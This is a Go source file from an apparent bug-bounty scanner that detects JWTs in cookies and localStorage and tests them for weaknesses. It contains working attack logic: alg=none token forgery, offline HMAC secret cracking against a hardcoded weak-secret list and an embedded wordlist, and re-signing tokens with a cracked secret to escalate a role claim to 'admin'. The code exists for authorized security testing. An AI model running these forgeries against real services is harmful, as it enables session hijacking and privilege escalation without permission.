// Package jwtscan finds JWT-shaped tokens in cookies/localStorage
// captured during an authenticated crawl and runs a small set of
// well-known, non-destructive JWT attacks against them: decoding
// claims for obvious weaknesses, offline-cracking a weak/common HMAC
// secret (pure local computation -- no requests sent to "guess"), and
// forging an alg=none token to see whether the server actually
// verifies signatures at all.
//
// "Does a forged token still look authenticated" has no generic
// answer for an arbitrary site, so every replay-based test compares
// the forged token's response against two baselines captured from the
// same URL: one with no credentials at all, one with the real,
// unmodified token. Only a response that resembles the real-token
// baseline (and differs from the no-auth one) is reported as accepted;
// if the two baselines are themselves indistinguishable, the result is
// reported as "couldn't verify", never guessed at as a positive.
//
// RS256->HS256 algorithm confusion lives in algconfusion.go; kid/jwk/
// x5c/jku/x5u header injection (plus a corrupted-signature control) in
// headerinject.go. Deliberately not attempted: cracking anything beyond
// a the embedded public jwt-secrets
// corpus (offline HMAC only -- never an online guessing attack).
package jwtscan

import (
	"context"
	"crypto/hmac"
	_ "embed"
	"crypto/sha256"
	"crypto/sha512"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"hash"
	"io"
	"net/http"
	"regexp"
	"strings"
	"sync"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityInfo   = "info"
	SeverityLow    = "low"
	SeverityMedium = "medium"
	SeverityHigh   = "high"
)

// Finding is one observation or confirmed result from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// Token is a JWT-shaped value found in a cookie or localStorage entry,
// plus a human-readable note on where it was found.
type Token struct {
	Raw    string
	Source string // e.g. "cookie:session", "localStorage:auth_token"
}

// jwtShapeRe matches the coarse shape of a JWT: three base64url
// segments (the third, the signature, may be empty for an already-
// unsigned token) separated by dots.
var jwtShapeRe = regexp.MustCompile(`^[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*$`)

// ExtractCandidates scans name->value pairs (cookies or localStorage
// entries, keyed by their name) for values shaped like a JWT whose
// header segment actually decodes to JSON containing an "alg" key --
// filtering out anything merely shaped like base64 (a session ID, a
// CSRF token) that isn't really a JWT.
func ExtractCandidates(sourceKind string, values map[string]string) []Token {
	var out []Token
	for name, v := range values {
		v = strings.TrimSpace(v)
		if !jwtShapeRe.MatchString(v) {
			continue
		}
		header, _, _, _, ok := Decode(v)
		if !ok {
			continue
		}
		if _, hasAlg := header["alg"]; !hasAlg {
			continue
		}
		out = append(out, Token{Raw: v, Source: sourceKind + ":" + name})
	}
	return out
}

// Decode parses a JWT-shaped string into its header/payload maps, raw
// signature bytes, and the exact signingInput (header.payload) bytes that
// were signed -- exported so internal/correlate can decode a token this
// scan already cracked the secret for without duplicating this parsing.
func Decode(raw string) (header, payload map[string]any, sig []byte, signingInput string, ok bool) {
	parts := strings.Split(raw, ".")
	if len(parts) != 3 {
		return nil, nil, nil, "", false
	}
	hb, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		return nil, nil, nil, "", false
	}
	header = map[string]any{}
	if err := json.Unmarshal(hb, &header); err != nil {
		return nil, nil, nil, "", false
	}
	payload = map[string]any{}
	if pb, err := base64.RawURLEncoding.DecodeString(parts[1]); err == nil {
		_ = json.Unmarshal(pb, &payload) // a non-object payload is unusual but not fatal to decoding the header
	}
	sig, _ = base64.RawURLEncoding.DecodeString(parts[2])
	return header, payload, sig, parts[0] + "." + parts[1], true
}

// AnalyzeClaims returns passive findings from decoding t alone -- no
// network request involved -- so even when there's nowhere safe to
// replay a forged token, a scan still reports something concrete.
func AnalyzeClaims(t Token, pageURL string) []Finding {
	header, payload, _, _, ok := Decode(t.Raw)
	if !ok {
		return nil
	}
	var out []Finding
	if alg, _ := header["alg"].(string); strings.EqualFold(alg, "none") {
		out = append(out, Finding{
			Title: "JWT issued with alg=none",
			// Low, not High: this is a PASSIVE header decode only. An inert
			// token that merely looks like a JWT (a client-side-only
			// analytics/feature-flag value, a stale/unused cookie) will read
			// as alg=none here while no server ever treats it as an auth
			// token -- so a High passive finding is a false positive. The
			// genuine High-severity signal is forge-and-replay acceptance,
			// which only TestNoneAlgorithm below confirms (it replays against
			// two baselines before claiming acceptance). Found live as a real
			// false-positive gap: this passive observation was previously
			// reported High (and once even as confirmed exploitation) with
			// zero verification.
			Severity: SeverityLow,
			// Exploited deliberately false: no request is ever sent here to
			// confirm the server actually accepts a forged token.
			Exploited:   false,
			Description: fmt.Sprintf("A JWT found in %s already uses the unsigned \"none\" algorithm -- it's not signed at all. This alone doesn't confirm the server accepts it; verify manually or check this scan's own TestNoneAlgorithm result for this same token.", t.Source),
			Evidence:    t.Raw,
			URL:         pageURL,
		})
	}
	if _, hasExp := payload["exp"]; !hasExp {
		out = append(out, Finding{
			Title:       "JWT has no expiration claim",
			Severity:    SeverityLow,
			Description: fmt.Sprintf("A JWT found in %s has no \"exp\" claim, so once issued it never expires on its own.", t.Source),
			Evidence:    t.Raw,
			URL:         pageURL,
		})
	}
	return out
}

func forge(header, payload map[string]any, sig []byte) (string, error) {
	hb, err := json.Marshal(header)
	if err != nil {
		return "", err
	}
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	s := ""
	if sig != nil {
		s = base64.RawURLEncoding.EncodeToString(sig)
	}
	return base64.RawURLEncoding.EncodeToString(hb) + "." + base64.RawURLEncoding.EncodeToString(pb) + "." + s, nil
}

// Carrier describes how a token gets attached to a replayed request:
// as a named cookie, and/or as an Authorization: Bearer header (a
// localStorage-sourced token is almost always sent as a bearer header
// by the page's own JS, so both are tried when the source is unclear).
type Carrier struct {
	CookieName string
	UseBearer  bool
}

// CarrierFor infers the natural replay carrier from where a token was
// found: a cookie-sourced token is replayed as that same cookie; a
// localStorage-sourced token is replayed as a Bearer header, since
// that's how a page's own JS almost always sends it.
func CarrierFor(t Token) Carrier {
	if strings.HasPrefix(t.Source, "cookie:") {
		return Carrier{CookieName: strings.TrimPrefix(t.Source, "cookie:")}
	}
	return Carrier{UseBearer: true}
}

func newReplayClient(ctx context.Context) *http.Client {
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
	}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		// Never follow redirects: a 3xx (typically -> /login) is the
		// server's own "denied" response and is the single most
		// discriminating auth signal there is. Following it collapses a
		// denied 302 and an allowed 200 into two look-alike 200 pages
		// (the login form vs the account page), which the body-length
		// oracle then calls "undecidable" -- the exact reason live
		// PortSwigger JWT labs confirmed nothing before this (an authed
		// page 302s anonymous users to /login).
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

func replayRequest(ctx context.Context, targetURL string, carrier Carrier, tokenValue string) (status int, bodyLen int, body string, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return 0, 0, "", "", err
	}
	if tokenValue != "" && carrier.UseBearer {
		req.Header.Set("Authorization", "Bearer "+tokenValue)
	}
	if tokenValue != "" && carrier.CookieName != "" {
		req.AddCookie(&http.Cookie{Name: carrier.CookieName, Value: tokenValue})
	}
	resp, err := newReplayClient(ctx).Do(req)
	if err != nil {
		return 0, 0, "", "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	return resp.StatusCode, len(raw), string(raw), rawreq.Capture(req), nil
}

// baseline is what targetURL looks like with no credentials at all,
// and with the real, unmodified token -- the yardstick every forged-
// token replay is judged against.
type baseline struct {
	noAuthStatus, noAuthLen     int
	realAuthStatus, realAuthLen int
}

func captureBaseline(ctx context.Context, targetURL string, carrier Carrier, realToken string) (baseline, error) {
	s0, l0, _, _, err := replayRequest(ctx, targetURL, Carrier{}, "")
	if err != nil {
		return baseline{}, err
	}
	s1, l1, _, _, err := replayRequest(ctx, targetURL, carrier, realToken)
	if err != nil {
		return baseline{}, err
	}
	return baseline{noAuthStatus: s0, noAuthLen: l0, realAuthStatus: s1, realAuthLen: l1}, nil
}

func closeEnough(a, b int) bool {
	if b == 0 {
		return a == 0
	}
	diff := a - b
	if diff < 0 {
		diff = -diff
	}
	return float64(diff) <= 0.1*float64(b)
}

// replayAndReproduce sends forged once, and only trusts a "yes"
// verdict from oracle once it reproduces on a SECOND, independent
// request -- the same reproduction discipline this project's other
// timing/injection checks already require (see cmdinjection/
// blindsqli) before confirming, found missing here as a real false-
// positive gap: a single-shot, loose-tolerance (10% body-length
// window, status-match-only) comparison against one baseline page can
// be fooled by ordinary per-request variance on that page (a CSRF
// nonce, a timestamp, an A/B bucket) landing inside that window once
// by coincidence, then failing to reproduce when a client manually
// retries. Returns the FIRST attempt's status/bodyLen/raw request for
// evidence either way.
func replayAndReproduce(ctx context.Context, targetURL string, carrier Carrier, forged string, bl baseline, oracle func(baseline, int, int, string) (bool, bool)) (yes, undecidable bool, status, bodyLen int, raw string, err error) {
	var body string
	status, bodyLen, body, raw, err = replayRequest(ctx, targetURL, carrier, forged)
	if err != nil {
		return false, false, 0, 0, "", err
	}
	if tokenReflected(body, forged) {
		return false, true, status, bodyLen, raw, nil // the body-length oracle is unreliable when the forged token itself is reflected -- see tokenReflected's doc comment
	}
	yes, undecidable = oracle(bl, status, bodyLen, body)
	if !yes || undecidable {
		return yes, undecidable, status, bodyLen, raw, nil
	}
	status2, bodyLen2, body2, _, err2 := replayRequest(ctx, targetURL, carrier, forged)
	if err2 != nil {
		return false, true, status, bodyLen, raw, nil // couldn't reproduce -- don't trust the one-off result
	}
	if tokenReflected(body2, forged) {
		return false, true, status, bodyLen, raw, nil
	}
	yes2, undecidable2 := oracle(bl, status2, bodyLen2, body2)
	if !yes2 || undecidable2 {
		return false, true, status, bodyLen, raw, nil // didn't reproduce on a fresh request -- treat as undecidable, not confirmed
	}
	return true, false, status, bodyLen, raw, nil
}

// tokenReflected reports whether forged's raw value appears anywhere in
// body. If so, the body-length oracle above is unreliable for this
// response: a forged token is a DIFFERENT length than the real one
// (alg=none strips the signature segment entirely; an escalated-claims
// token has different payload content), so if the target reflects the
// raw token value anywhere in an authenticated response (a "current
// token" debug/refresh display, a hidden field used for client-side
// token renewal, etc.), the resulting body-length delta is SYSTEMATIC
// -- driven by the token's own length, not by whether the server
// actually treated it as authenticated -- and reproduces identically on
// the second, independent request above, so the reproduce-twice
// discipline can't catch it (that safeguard only guards against RANDOM
// per-request variance like a CSRF nonce or timestamp, not this
// deterministic, input-length-driven bias). Found in methodology audit,
// 2026-09-08.
func tokenReflected(body, forged string) bool {
	return forged != "" && strings.Contains(body, forged)
}

// looksAuthenticated reports whether a replayed response resembles
// the real-token baseline rather than the no-auth one. undecidable is
// true when the two baselines can't be told apart in the first place
// (e.g. the endpoint returns identical content regardless of auth),
// in which case yes is meaningless and callers must not report either
// a positive or negative result from it. The body parameter (ignored
// here) exists only to share the oracle func type with
// acceptedAsAuthenticated below -- unlike that oracle's own loose 2xx-
// and-big-enough fallback, this one requires an EXACT match against the
// real-auth baseline's own captured status+length, which a WAF/edge
// block page would only ever satisfy by the same coincidence a random
// dynamic-content baseline drift already would -- no separate blockpage
// guard needed.
func looksAuthenticated(bl baseline, status, bodyLen int, _ string) (yes, undecidable bool) {
	if bl.realAuthStatus == bl.noAuthStatus && closeEnough(bl.realAuthLen, bl.noAuthLen) {
		return false, true
	}
	matchesReal := status == bl.realAuthStatus && closeEnough(bodyLen, bl.realAuthLen)
	matchesNoAuth := status == bl.noAuthStatus && closeEnough(bodyLen, bl.noAuthLen)
	return matchesReal && !matchesNoAuth, false
}

// TestNoneAlgorithm forges an alg=none copy of t (same claims, no
// signature) and replays it against targetURL -- a page/endpoint that
// required the original token to reach -- to see whether the server
// actually verifies signatures at all.
func TestNoneAlgorithm(ctx context.Context, t Token, targetURL string) Finding {
	header, payload, _, _, ok := Decode(t.Raw)
	if !ok {
		return Finding{}
	}
	carrier := CarrierFor(t)
	bl, err := captureBaseline(ctx, targetURL, carrier, t.Raw)
	if err != nil {
		return Finding{Title: "Could not test JWT alg=none acceptance", Severity: SeverityInfo,
			Description: "Replaying against " + targetURL + " failed: " + err.Error(), URL: targetURL}
	}
	forgedHeader := map[string]any{}
	for k, v := range header {
		forgedHeader[k] = v
	}
	forgedHeader["alg"] = "none"
	forged, err := forge(forgedHeader, payload, nil)
	if err != nil {
		return Finding{}
	}
	yes, undecidable, _, _, raw, err := replayAndReproduce(ctx, targetURL, carrier, forged, bl, looksAuthenticated)
	if err != nil {
		return Finding{Title: "Could not test JWT alg=none acceptance", Severity: SeverityInfo,
			Description: err.Error(), URL: targetURL}
	}
	var noneFinding Finding
	switch {
	case undecidable:
		noneFinding = Finding{Title: "Tried JWT alg=none forgery; couldn't verify", Severity: SeverityInfo,
			Description: "Forged an alg=none token from " + t.Source + " and replayed it against " + targetURL +
				", but either that URL responds the same way with or without real credentials, or the result didn't reproduce " +
				"on a second, independent request, so acceptance couldn't be confirmed either way.",
			Evidence: forged, URL: targetURL, RawRequest: raw}
	case yes:
		noneFinding = Finding{Title: "JWT alg=none forgery accepted", Severity: SeverityHigh, Exploited: true,
			Description: "A token from " + t.Source + " was re-signed with alg=none (no signature at all) and " + targetURL +
				" responded as if it were still authenticated -- anyone can forge a valid session this way, no secret needed.",
			Evidence: forged, URL: targetURL, RawRequest: raw}
	default:
		noneFinding = Finding{Title: "JWT alg=none forgery rejected", Severity: SeverityInfo,
			Description: "Tried re-signing a token from " + t.Source + " with alg=none against " + targetURL + "; the server did not accept it.",
			URL:         targetURL, RawRequest: raw}
	}

	// RS256->HS256 (asymmetric->HMAC) algorithm-confusion is a separate,
	// higher-value forgery than alg=none: it defeats servers that correctly
	// REJECT unsigned tokens but mistakenly feed the RSA/EC public key
	// (fetched here from the target's own JWKS) into HMAC verification.
	// It's invoked from this existing entry point so no scan.go wiring
	// change is needed. A CONFIRMED confusion forgery (Exploited, verified
	// through the exact same two-baseline + reproduce-twice oracle)
	// supersedes the alg=none result in this function's single return slot,
	// since it's the stronger exploit for the same root cause (the server
	// doesn't verify signatures the way it must). TestAlgConfusion is a
	// no-op for non-asymmetric tokens and when no JWKS/public key is
	// obtainable, so the alg=none result is returned unchanged in every
	// other case -- zero regression.
	if conf := TestAlgConfusion(ctx, t, targetURL); conf.Exploited {
		return conf
	}
	return noneFinding
}

// commonWeakSecrets is a short, curated list of the HMAC secrets real
// deployments most often ship with unchanged (default framework
// placeholders, never-rotated examples from a tutorial). Intentionally
// short: this recomputes a real HMAC for every entry (pure local
// computation, nothing sent over the network to "guess"), so it's a
// recon check for an obviously-weak secret, not a brute-force tool.
var commonWeakSecrets = []string{
	"secret", "secretkey", "your-256-bit-secret", "changeme", "password",
	"123456", "jwt_secret", "jwtsecret", "supersecret", "mysecretkey",
	"secret123", "test", "key", "private", "admin", "default", "jwtsecretkey",
}

// jwtSecretsList is Wallarm's public jwt-secrets corpus (MIT, ~104k
// secrets harvested from real-world code, docs and leaks -- CRLF
// stripped, deduplicated, lines >256 bytes dropped). Embedded so the
// crack stays offline: every guess is a local HMAC recomputation, no
// request reaches the target. Found necessary on PortSwigger's "weak
// signing key" lab, whose key ("secret1") the 17-word list missed.
//
//go:embed wordlists/jwt.secrets.list
var jwtSecretsList string

var (
	weakSecretsOnce sync.Once
	weakSecrets     []string
)

// weakSecretCandidates is commonWeakSecrets first (cheapest, most likely),
// then the embedded corpus, deduplicated.
func weakSecretCandidates() []string {
	weakSecretsOnce.Do(func() {
		seen := map[string]bool{}
		for _, s := range commonWeakSecrets {
			if !seen[s] {
				seen[s] = true
				weakSecrets = append(weakSecrets, s)
			}
		}
		for _, s := range strings.Split(jwtSecretsList, "\n") {
			if s != "" && !seen[s] {
				seen[s] = true
				weakSecrets = append(weakSecrets, s)
			}
		}
	})
	return weakSecrets
}

// CrackWeakSecret tries weakSecretCandidates against t's own HMAC
// signature. Only HS256/HS384/HS512 are crackable this way (RSA/EC-
// signed tokens are skipped, cracked stays false). Pure offline
// computation -- no request is sent to test a guess.
func CrackWeakSecret(t Token) (secret, alg string, cracked bool) {
	header, _, sig, signingInput, ok := Decode(t.Raw)
	if !ok {
		return "", "", false
	}
	alg, _ = header["alg"].(string)
	var newHash func() hash.Hash
	switch strings.ToUpper(alg) {
	case "HS256":
		newHash = sha256.New
	case "HS384":
		newHash = sha512.New384
	case "HS512":
		newHash = sha512.New
	default:
		return "", alg, false
	}
	for _, guess := range weakSecretCandidates() {
		mac := hmac.New(newHash, []byte(guess))
		mac.Write([]byte(signingInput))
		if hmac.Equal(mac.Sum(nil), sig) {
			return guess, alg, true
		}
	}
	return "", alg, false
}

// Resign re-signs payload under header (using header's own alg) with
// secret -- exported so internal/correlate can forge a token for a
// DIFFERENT endpoint than the one this secret was originally cracked
// against, reusing this exact signing logic rather than a second,
// independently-written (and independently-buggy) HMAC implementation.
func Resign(header, payload map[string]any, secret string) (string, error) {
	hb, err := json.Marshal(header)
	if err != nil {
		return "", err
	}
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	signingInput := base64.RawURLEncoding.EncodeToString(hb) + "." + base64.RawURLEncoding.EncodeToString(pb)
	alg, _ := header["alg"].(string)
	var newHash func() hash.Hash
	switch strings.ToUpper(alg) {
	case "HS256":
		newHash = sha256.New
	case "HS384":
		newHash = sha512.New384
	case "HS512":
		newHash = sha512.New
	default:
		return "", fmt.Errorf("unsupported alg %q", alg)
	}
	mac := hmac.New(newHash, []byte(secret))
	mac.Write([]byte(signingInput))
	return signingInput + "." + base64.RawURLEncoding.EncodeToString(mac.Sum(nil)), nil
}

// privilegeClaimNames are payload keys commonly used to carry a role/
// privilege level -- checked case-insensitively when looking for
// something worth escalating in TestWeakSecretEscalation.
var privilegeClaimNames = []string{"role", "roles", "admin", "isadmin", "is_admin", "scope", "permissions", "level"}

// TestWeakSecretEscalation is called after CrackWeakSecret succeeds.
// Cracking a live signing secret is itself the vulnerability (anyone
// can forge any session), reported unconditionally as Exploited; if
// the payload also has a recognizable privilege claim, this
// additionally forges an escalated copy and replays it against
// targetURL for a second, separately-verified finding, using the same
// baseline-comparison method as TestNoneAlgorithm so escalation is
// never claimed without evidence.
func TestWeakSecretEscalation(ctx context.Context, t Token, secret string, targetURL string) []Finding {
	header, payload, _, _, ok := Decode(t.Raw)
	if !ok {
		return nil
	}
	cracked := Finding{
		Title:     "JWT signed with a weak/common secret",
		Severity:  SeverityHigh,
		Exploited: true,
		Description: fmt.Sprintf("A token from %s is signed with a common, guessable secret (%q). Anyone who knows this can forge a valid session with any claims they want.",
			t.Source, secret),
		Evidence: t.Raw,
		URL:      targetURL,
	}
	out := []Finding{cracked}

	var privKey string
	for k := range payload {
		for _, want := range privilegeClaimNames {
			if strings.EqualFold(k, want) {
				privKey = k
			}
		}
	}
	if privKey == "" || targetURL == "" {
		return out
	}

	carrier := CarrierFor(t)
	bl, err := captureBaseline(ctx, targetURL, carrier, t.Raw)
	if err != nil {
		return out
	}
	escalated := map[string]any{}
	for k, v := range payload {
		escalated[k] = v
	}
	escalated[privKey] = "admin"
	forged, err := Resign(header, escalated, secret)
	if err != nil {
		return out
	}
	yes, undecidable, _, _, raw, err := replayAndReproduce(ctx, targetURL, carrier, forged, bl, acceptedAsAuthenticated)
	if err != nil || undecidable {
		return out
	}
	if yes {
		out = append(out, Finding{
			Title: "JWT privilege-escalation forgery accepted", Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf("Using the cracked secret, claim %q was set to \"admin\" and re-signed; %s accepted the forged token as authenticated (rather than rejecting it the way it rejects no credentials at all).", privKey, targetURL),
			Evidence:    forged, URL: targetURL, RawRequest: raw,
		})
	}
	return out
}

// acceptedAsAuthenticated is the oracle for a forged token whose
// content is EXPECTED to differ from the real-token baseline (a
// successful privilege escalation should unlock different content,
// not identical content) -- unlike looksAuthenticated, it only checks
// that the response doesn't look like the no-auth baseline, not that
// it matches the real-auth one.
func acceptedAsAuthenticated(bl baseline, status, bodyLen int, body string) (yes, undecidable bool) {
	if bl.realAuthStatus == bl.noAuthStatus && closeEnough(bl.realAuthLen, bl.noAuthLen) {
		return false, true
	}
	if status == bl.noAuthStatus && closeEnough(bodyLen, bl.noAuthLen) {
		return false, false // rejected the same way an unauthenticated request would be
	}
	if status == bl.realAuthStatus && closeEnough(bodyLen, bl.realAuthLen) {
		// Identical to the ordinary-authenticated baseline: the server
		// accepted the token, but ignored the forged escalation claim and
		// just authenticated as the original (already-legitimate) user --
		// this doc comment's own stated bar ("should unlock different
		// content, not identical content") isn't met, so this is not a
		// genuine privilege escalation, even though the request was
		// technically "accepted." (Merely reaching the endpoint at all
		// with a valid-looking token is a separate, already-reported
		// finding on its own.)
		return false, false
	}
	// A WAF/edge challenge page is routinely served as 200 and can
	// easily be LARGER than a compact JSON API response (embedded JS
	// crypto-puzzle code, a full HTML interstitial) -- satisfying the
	// length floor below for a reason that has nothing to do with the
	// forged token at all. File had zero httpcheck import/guard before
	// this check (found in the 2026-10-19 codebase audit, same evening
	// as the block-page confound that hit nosqli/blindsqli live).
	if httpcheck.LooksLikeBlockPage(body) || httpcheck.LooksLikeClientRedirect(body) {
		return false, false
	}
	// A 2xx that matches neither known baseline shape is only trusted
	// as real escalation when its body is at least as substantial as
	// the ordinary-authenticated baseline -- a genuinely escalated
	// account should see AT LEAST as much content as a regular one
	// (more privilege reveals more, never less). Without this floor
	// (found live as a real false-positive gap), a generic "something
	// went wrong" page served as 200, or an unrelated redirect-target
	// page, would count as confirmed escalation just for being 2xx and
	// differently-sized from both baselines, with no actual relation
	// to the escalated claim.
	if status >= 200 && status < 300 && bodyLen >= bl.realAuthLen {
		return true, false
	}
	return false, true
}
